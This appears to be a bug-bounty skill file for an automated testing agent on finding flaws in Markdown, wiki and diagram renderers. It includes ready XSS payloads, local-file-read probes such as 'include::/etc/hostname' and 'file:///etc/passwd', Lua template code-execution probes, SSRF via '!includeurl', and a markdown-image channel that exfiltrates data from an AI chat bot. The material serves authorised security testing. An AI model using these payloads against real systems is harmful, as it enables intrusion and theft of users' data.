---
name: markup_rendering
description: Markdown, wiki and diagram renderers (GFM, CommonMark extensions, reference filters, RDoc/AsciiDoc/MediaWiki/Textile, Mermaid, KaTeX/MathJax, PlantUML) — sanitizer-order bugs, filter-chain XSS, local file read and RCE through renderer features, and rendering DoS
---

# Markup Rendering (Markdown, Wiki and Diagram Engines)

Anywhere users write formatted text — comments, issues, wikis, READMEs,
release notes, chat, AI-assistant replies — a renderer turns text into HTML,
usually through a **chain**: parser → extension filters (mentions, issue
references, emoji, autolinks) → sanitizer → post-processors (syntax
highlighting, diagram/math rendering in the browser). The paid bugs live in
the gaps of that chain: a filter that runs **after** the sanitizer, a
re-encoding step that turns escaped text back into tags, an alternative
markup language with weaker rules, or a renderer feature that reads files
or executes code. GitLab alone paid $16k, $5k, $3.5k and several $3k reports
for exactly these.

## Attack surface

| Where | What to fingerprint |
|---|---|
| Comments, issues, PR/MR descriptions, wikis, snippets, release notes, chat, support tickets | which syntax is accepted (GFM tables, task lists, footnotes, raw HTML?) |
| Wiki page formats | many products accept several: Markdown, RDoc, AsciiDoc, Org, Textile, reStructuredText, MediaWiki/Creole — each its own parser and sanitizer (GitLab Markup / `github-markup`) |
| Reference and mention filters | `#123`, `!45`, `@user`, `~label`, `%milestone`, `group/project#1`, design/commit/snippet links |
| Client-side renderers | Mermaid, PlantUML, KaTeX/MathJax, Vega, Graphviz, syntax highlighters, embedded iframes |
| Server-side renderers | Kramdown/Redcarpet/CommonMarker, Pandoc, AsciiDoctor (`include::`), Sphinx/RST, RDoc, WikiCloth, wiki-to-PDF/HTML exports |
| Indirect markdown | AI chat replies rendered as markdown (`llm_prompt_injection`), email templates, notifications, README previews, package registries |

## Detection — probe and signal

First learn the pipeline: post a canary with one construct per line and read
the **rendered HTML** (`browser_snapshot` / `browser_evaluate` with
`document.querySelector(...).innerHTML`), not the screenshot.

| Probe | Vulnerable signal |
|---|---|
| Raw HTML: `<b>bz</b>`, `<img src=x onerror=alert(1)>`, `<details open ontoggle=alert(1)>` | tags survive → sanitizer allowlist; event handlers survive → XSS |
| Link schemes: `[x](javascript:alert(1))`, `[x](JaVaScRiPt:alert(1))`, `[x](javascript&#58;alert(1))`, `<javascript:alert(1)>` autolink, `[x]: javascript:alert(1)` reference definition | `href` keeps the scheme |
| Attribute breakouts: `![x"onerror="alert(1)](x)`, `[x](https://a "title\"onmouseover=alert(1) x=\"")` | quote escaping missing in alt/title |
| Parser confusion (HackerOne #299728): `</http:<marquee>hello`, mixing `_`, `@`, autolinks and angle brackets | tag fragments produced by autolinking inside another construct |
| Reference filters: `#1`, `@user`, project/design/commit links with HTML-encoded payloads in the path or label (`&lt;img src=x onerror=alert(1)&gt;`) | the filter builds HTML **after** sanitizing, or decodes `data-original`-style attributes (GitLab DesignReferenceFilter $16k, ReferenceRedactorFilter $5k) |
| Redaction path: a reference to an object the viewer cannot see, containing encoded HTML | the "redacted" fallback renders decoded HTML |
| Alternative formats: create the same content as `.rdoc`, `.adoc`, `.textile`, `.org`, `.rst`, `.mediawiki` | weaker sanitizer: RDoc `{<img ...>}[link]` kept `class`/size attributes (GitLab #662287) |
| AsciiDoc / RST server features: `include::/etc/hostname[]`, `image::file:///etc/passwd[]`, RST `.. include:: /etc/hostname`, `.. raw:: html` | file content in output (local file read) |
| MediaWiki/WikiCloth extensions: `{{#luaexpr:1+1}}`, `<lua>...</lua>`, template expansion | evaluated → code execution (GitLab #1401444) |
| Mermaid: `%%{init: {"__proto__": {...}}}%%` directives, `click` callbacks, `securityLevel` overrides, HTML labels | prototype pollution / DOM XSS (GitLab #1106238, #1103258) |
| KaTeX/MathJax: `\href{javascript:alert(1)}{x}`, `\url{}`, `\htmlClass`, `trust` options; huge `\def` recursion | XSS / DoS |
| PlantUML / Kroki / Graphviz server: `!include /etc/hostname`, `!includeurl http://<id>.oast.fun/` | file read / SSRF |
| Markdown image rendering by an AI bot: `![x](https://<id>.oast.fun/?d=...)` in a prompt the bot echoes | exfiltration channel (`llm_prompt_injection`) |
| CSS: `style` attribute allowed, `<div class="...">` with the app's own classes | full-page overlay / clickjacking-style phishing in a trusted page (GitLab RDoc class abuse) |
| Size: thousands of nested `>` quotes, `[[[[[`, long emphasis runs `*_*_*_`, Mermaid with huge loops, autolink of a 1 MB URL, `/api/markdown` unauthenticated | super-linear render time (GitHub #1619604 DoS) — prove with sizes, never flood (`application_dos`) |

Preview endpoints render the same pipeline without saving: `POST /api/markdown`,
`/preview_markdown`, GraphQL `markdownPreview` — use them to iterate quietly,
then prove once in a real stored location viewed by your second account.

## Payloads that commonly survive sanitizers

```markdown
<details open ontoggle=alert(document.domain)>x</details>
[a](javascript:alert(document.domain))
[a](&#x6A;avascript:alert(document.domain))
![a](x"onerror="alert(document.domain))
<a href="https://example.org" id="x" class="js-..." data-...>  <!-- app-class/data-attribute gadgets -->
%%{init: {"themeCSS": "}</style><img src=x onerror=alert(1)><style>"}}%%
$$\href{javascript:alert(1)}{click}$$
```

Pair any surviving `id`/`class`/`data-*` attribute with the page's own JS:
DOM clobbering (`<a id=config href=...>`) and app-specific `data-` handlers
turn "harmless attributes" into script (`xss` §DOM clobbering).

## Proof standard

- The markup you submitted, the stored location, and the rendered HTML node
  showing the injected tag/attribute.
- Script execution in **your second account's** browser viewing it
  (`document.domain` in the dialog or a marker set by the payload).
- For file read: a harmless file (`/etc/hostname`) in the rendered output or
  export. For Lua/template evaluation: `1+1` → `2`, then stop (`rce`).
- For DoS: a size → render-time table from single requests (`application_dos`).

## Anti-patterns

- Reporting allowed formatting (`<b>`, tables) or `target=_blank` links as XSS.
- XSS that only fires in the editor preview of your own draft, never in a stored view.
- Assuming the Markdown sanitizer also covers wiki formats, diagrams and math — test each format separately.
- Flooding the markdown API to "prove" DoS.

## Real-world patterns

`search_disclosed_reports(query="markdown")`, `query="mermaid"`, `query="wiki rdoc"`, `query="reference filter"`:

- GitLab #1212067 — stored XSS through the DesignReferenceFilter link pattern ($16,000).
- GitLab #836649 — stored XSS when redacting references (`data-original` decoded) ($5,000).
- HackerOne #299728 — markdown autolink parsing inserted tags with event handlers ($5,000).
- Mail.ru #518641 — local file read through a "markdown" plugin ($6,000).
- GitLab #1401444 — RCE via WikiCloth (MediaWiki) Lua extension ($3,000); #662287 — RDoc wiki XSS/overlay ($3,500).
- GitLab #1106238 — Mermaid directive prototype pollution → stored XSS; #470067 — Mermaid DoS.
- IBB #2438265 — RCE via `.rdoc_options` in RDoc (CVE-2024-27281).
- GitHub #1619604 — unauthenticated DoS through the markdown API.
- Shopify #2509022 — XSS via markdown image rendering in an AI chat bot greeting.

## Tells from disclosed reports
- **GitLab paid $5–16k repeatedly for:** DesignReferenceFilter unescaping, Kroki `lang` attribute injection, redaction of references, custom emoji, notes, Mermaid prototype pollution, quick commands echoing contact names, RDoc wiki pages.
- **Kramdown inline options** set a formatter class, giving RCE ($20k). Other markup gems (WikiCloth plus rubyluabridge) gave RCE.
- **Link escaping edge cases** (`\` in `<http://…>` links) and spoofed React objects in JSON (HackerOne $5k).
- **Edit, preview and scheduled views** use different code paths from the live view (Reddit scheduled posts).
